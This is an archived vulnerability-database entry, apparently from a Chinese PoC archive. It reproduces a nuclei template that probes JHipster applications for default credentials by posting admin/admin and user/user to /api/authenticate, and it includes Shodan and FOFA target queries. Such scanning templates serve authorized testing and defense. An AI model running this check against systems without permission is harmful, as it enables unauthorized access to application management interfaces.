---
title: 'jhipster-default-login: JHipster Platform - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: JHipster default login
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jhipster-default-login.yaml
biupoc_url: https://poc.biu.life/ti/kn75Ce1hjrZRn_n1ZVtOfEWeLOmG7NHQIj_nLUDMq9lT8vDRgpUT3bMEB8dbDNptUEA4qchOm9cAAjghBOIcezcPJU18vJ0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jhipster-default-login.yaml
- https://www.jhipster.tech/security/
- https://pentest-tools.com/vulnerabilities-exploits/jhipster-platform-default-login_28644
- https://www.jhipster.tech/documentation-archive/v8.7.0/jhipster-registry/
- https://stackoverflow.com/questions/48376338/what-is-the-default-password-of-system-in-jhipster
- https://jhipster.springdev.io/security/
- https://github.com/jhipster/generator-jhipster/issues/26869
---

# jhipster-default-login: JHipster Platform - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kn75Ce1hjrZRn_n1ZVtOfEWeLOmG7NHQIj_nLUDMq9lT8vDRgpUT3bMEB8dbDNptUEA4qchOm9cAAjghBOIcezcPJU18vJ0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JHipster default login
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

Detects the presence of JHipster application dashboard or API endpoints that allow authentication using default credentials. JHipster applications by default are often configured with the username "admin" and password "admin", potentially exposing application management interfaces or sensitive APIs if not changed after deployment.

## PoC

```yaml
id: jhipster-default-login

info:
  name: JHipster Platform - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Detects the presence of JHipster application dashboard or API endpoints that allow authentication using default credentials. JHipster applications by default are often configured with the username "admin" and password "admin", potentially exposing application management interfaces or sensitive APIs if not changed after deployment.
  reference:
    - https://www.jhipster.tech/security/
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"JHipster"
    fofa-query: title="JHipster"
  tags: jhipster,default-login,exposure,misconfig,vuln

http:
  - raw:
      - |
        POST /api/authenticate HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","rememberMe":false}

    payloads:
      username:
        - "admin"
        - "user"
      password:
        - "admin"
        - "user"
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"id_token":"ey'

      - type: word
        part: header
        words:
          - "application/json"
          - "Authorization: Bearer"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ef16f463b6a570534cbab913dd16b5532b7eae42c53c651d63bcf570dd9f2375022072445ab7efc9684805ab7f12cd99ec3c60b07b3088cd9e50e45fd4af8f1045a9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_jhipster-default-login-jhipster-platform-default-login.yaml`](../../pocs/2026/2026_jhipster-default-login-jhipster-platform-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jhipster-default-login.yaml
- https://www.jhipster.tech/security/
- https://pentest-tools.com/vulnerabilities-exploits/jhipster-platform-default-login_28644
- https://www.jhipster.tech/documentation-archive/v8.7.0/jhipster-registry/
- https://stackoverflow.com/questions/48376338/what-is-the-default-password-of-system-in-jhipster
- https://jhipster.springdev.io/security/
- https://github.com/jhipster/generator-jhipster/issues/26869
